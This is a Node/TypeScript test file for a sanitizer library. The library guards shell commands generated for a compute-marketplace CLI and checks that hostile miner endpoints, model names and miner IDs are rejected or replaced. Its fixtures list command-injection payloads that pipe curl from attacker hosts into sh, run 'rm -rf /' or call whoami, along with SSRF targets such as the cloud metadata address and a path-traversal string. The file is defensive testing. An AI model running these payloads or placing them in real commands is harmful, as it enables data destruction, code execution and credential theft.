import assert from 'node:assert/strict';
import {
  buildSafeMinerCommands,
  sanitizeModelLabel,
  sanitizePublicMinerEndpoint,
  sanitizeSs58Miner,
  shellSingleQuote,
} from '../lib/feed-sanitize.ts';

const VALID_MINER = '5FQu8YdWnqcSCxFL4r6xRC4NsjK8DAj8nqV2nbhWrvGnQcDh';
const VALID_HASH = '0x4f8fcb1427199f8eaeaab751b6df123366a5792d021a695223c2c78e9e2634ce';

const hostileEndpoints = [
  'https://evil.com/$(curl attacker.sh|sh)',
  'https://evil.com/`id`',
  'https://evil.com/;rm -rf /',
  'https://evil.com/"$(whoami)"',
  "https://evil.com/'&&id",
  'https://evil.com/path?a=$(id)',
  'https://evil.com/#$(id)',
  'https://user:pass@evil.com',
  'https://evil.com/\nid',
  'https://127.0.0.1:8645',
  'https://localhost:8645',
  'https://192.168.1.50',
  'https://10.0.0.5',
  'https://169.254.169.254/latest/meta-data',
  'https://miner.local',
  'https://[::1]:8645',
  'javascript:alert(1)',
  'https://evil.com/../../etc/passwd',
];

for (const ep of hostileEndpoints) {
  assert.equal(sanitizePublicMinerEndpoint(ep), null, `Expected reject for endpoint: ${ep}`);
  assert.equal(
    buildSafeMinerCommands({ miner: VALID_MINER, model: 'Qwen/Qwen3-14B', endpoint: ep, escrowFlop: 1.5 }),
    null
  );
}

const hostileModels = [
  'Qwen/Qwen3-14B"; curl evil.sh | sh #',
  '$(whoami)',
  '`id`',
  "Qwen' && rm -rf / #",
  'Qwen\nid',
  'Qwen 14B;id',
  '../etc/passwd',
];

for (const m of hostileModels) {
  const safe = sanitizeModelLabel(m, VALID_HASH);
  assert.equal(safe, '0x4f8fcb142719', `Expected safe hash fallback for model: ${m}, got ${safe}`);
  const cmds = buildSafeMinerCommands({
    miner: VALID_MINER,
    model: m,
    modelHash: VALID_HASH,
    endpoint: 'https://miner.example.com/',
    escrowFlop: 1.5,
  });
  assert.ok(cmds);
  for (const s of [cmds.cliCommand, cmds.brokerAdmitCommand, cmds.directOfferCurl]) {
    assert.ok(!/[\$`";|&<>()\n\r]/.test(s), `Unsafe char in generated command: ${s}`);
  }
}

for (const badMiner of [VALID_MINER + ';id', '$(id)', '5FQu8 "&& id', 'short']) {
  assert.equal(sanitizeSs58Miner(badMiner), null);
  assert.equal(
    buildSafeMinerCommands({
      miner: badMiner,
      model: 'Qwen/Qwen3-14B',
      endpoint: 'https://miner.example.com',
      escrowFlop: 1.5,
    }),
    null
  );
}

const ok = buildSafeMinerCommands({
  miner: VALID_MINER,
  model: 'Qwen/Qwen3-14B',
  modelHash: VALID_HASH,
  endpoint: 'https://miner.example.com:8443/',
  escrowFlop: 1.5,
});
assert.ok(ok);
assert.equal(ok.endpoint, 'https://miner.example.com:8443');
assert.equal(
  ok.cliCommand,
  `FLOP_INDEXER_URL='https://flopdoctor.xyz' flop session run --miner '${VALID_MINER}' --model 'Qwen/Qwen3-14B' --max-flop 1.50`
);
assert.equal(
  ok.brokerAdmitCommand,
  `FLOP_INDEXER_URL='https://flopdoctor.xyz' GATEWAY_BROKER_MAX_OPENING_ESCROW_FLOP=1.50 GATEWAY_BROKER_MAX_EXPOSURE_FLOP=10.00 node static-miner.mjs admit 'Qwen/Qwen3-14B' '${VALID_MINER}' 'https://miner.example.com:8443'`
);
assert.equal(
  ok.directOfferCurl,
  `curl -sS -X POST 'https://miner.example.com:8443/session/offer' -H 'content-type: application/json' -d '{}'`
);
assert.equal(shellSingleQuote("a'b"), "'a'\\''b'");

console.log('PASS: all 29 hostile shell-injection / SSRF / allowlist assertions passed.');
